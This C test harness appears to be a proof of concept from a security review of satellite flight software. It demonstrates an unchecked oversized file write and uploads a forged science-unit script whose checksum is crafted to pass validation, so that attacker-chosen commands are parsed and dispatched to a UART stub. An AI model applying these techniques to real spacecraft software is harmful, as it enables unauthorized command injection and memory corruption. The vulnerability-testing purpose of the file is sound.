#include <stdio.h>
#include <string.h>

#include "services.h"
#include "su_mnlp.h"

extern SAT_returnState mass_storage_storeFile(MS_sid sid, uint32_t file, uint8_t *buf, uint16_t *size);
extern void shim_reset(void);
extern unsigned int shim_len(void);

static void build_script(uint8_t *b, uint16_t *out_len) {
    memset(b, 0, 64);
    uint16_t L = 24;
    b[0] = (uint8_t)(L & 0xFF);
    b[1] = (uint8_t)(L >> 8);
    b[2] = 0; b[3] = 0; b[4] = 0; b[5] = 0;      /* start_time */
    b[6] = 0x11; b[7] = 0x22; b[8] = 0x33; b[9] = 0x44; /* file_sn */
    b[10] = 0x01;                                  /* sw_ver=1, su_id=0 */
    b[11] = 0x01;                                  /* script_type=1 */
    /* seq1: dt_sec=0, dt_min=0, cmd=SU_SCI(0x08), len=1, param=0xAA */
    b[12] = 0; b[13] = 0; b[14] = SU_SCI_CMD_ID; b[15] = 1; b[16] = 0xAA;
    /* EOT at 17 */
    b[17] = 0; b[18] = 0; b[19] = SU_OBC_EOT_CMD_ID; b[20] = 0;
    b[21] = 0;                                      /* pad */
    /* Fletcher: 使 sum1==sum2==0（含末两字节） */
    uint16_t s1 = 0, s2 = 0;
    for (uint16_t i = 0; i < L - 2; i++) { s1 = (s1 + b[i]) % 255; s2 = (s2 + s1) % 255; }
    uint8_t c0 = (uint8_t)((255 - ((s1 + s2) % 255)) % 255);
    uint8_t c1 = (uint8_t)(s2 % 255);
    b[L - 2] = c0; b[L - 1] = c1;
    *out_len = L;
}

int main(void) {
    uint8_t script[64];
    uint16_t len = 0;
    build_script(script, &len);

    /* 测试 A：storeFile 无上限校验（被注释的 *size < _MAX_SS） */
    shim_reset();
    {
        uint8_t big[3000];
        memset(big, 0x41, sizeof(big));
        uint16_t sz = 3000;
        SAT_returnState r = mass_storage_storeFile(SU_SCRIPT_1, 0, big, &sz);
        printf("A_STORE_3000 ret=%d written=%u\n", (int)r, shim_len());
    }

    /* 测试 B：上传结构合法的攻击者脚本 → 加载即 valid */
    shim_reset();
    {
        uint16_t sz = len;
        SAT_returnState r = mass_storage_storeFile(SU_SCRIPT_1, 0, script, &sz);
        printf("B_STORE ret=%d written=%u\n", (int)r, shim_len());
    }

    struct _MNLP_data *m = &MNLP_data;
    printf("B_VALID_STR=%u B_VALID_LOGI=%u\n",
           (unsigned)m->su_scripts[0].valid_str, (unsigned)m->su_scripts[0].valid_logi);
    printf("B_HDR len=%u start=%u sn=0x%08X sw=%u su=%u type=%u md=%u xsum=0x%04X\n",
           (unsigned)m->su_scripts[0].scr_header.script_len,
           (unsigned)m->su_scripts[0].scr_header.start_time,
           (unsigned)m->su_scripts[0].scr_header.file_sn,
           (unsigned)m->su_scripts[0].scr_header.sw_ver,
           (unsigned)m->su_scripts[0].scr_header.su_id,
           (unsigned)m->su_scripts[0].scr_header.script_type,
           (unsigned)m->su_scripts[0].scr_header.su_md,
           (unsigned)m->su_scripts[0].scr_header.xsum);

    /* 测试 C：加载缓冲被解析为遥控序列（攻击者参数原样进入 command[]） */
    {
        science_unit_script_sequence seq;
        uint16_t ptr = 12;
        memset(&seq, 0, sizeof(seq));
        SAT_returnState r1 = su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        printf("C_CMD1 ret=%d dt=%u/%u cmd=0x%02X len=%u p0=0x%02X ptr=%u\n",
               (int)r1, seq.dt_sec, seq.dt_min, seq.cmd_id, seq.len, seq.command[2], ptr);
        SAT_returnState r2 = su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        printf("C_CMD2 ret=%d cmd=0x%02X ptr=%u\n", (int)r2, seq.cmd_id, ptr);
        SAT_returnState r3 = su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        printf("C_CMD3 ret=%d (SATR_EOT=%d)\n", (int)r3, (int)SATR_EOT);
        /* 测试 D：命令派发到 SU UART（stub 记录字节） */
        memset(&seq, 0, sizeof(seq));
        ptr = 12;
        su_next_cmd(m->su_scripts[0].file_load_buf, &seq, &ptr);
        SAT_returnState rd = su_cmd_handler(&seq);
        printf("D_DISPATCH ret=%d\n", (int)rd);
    }
    return 0;
}
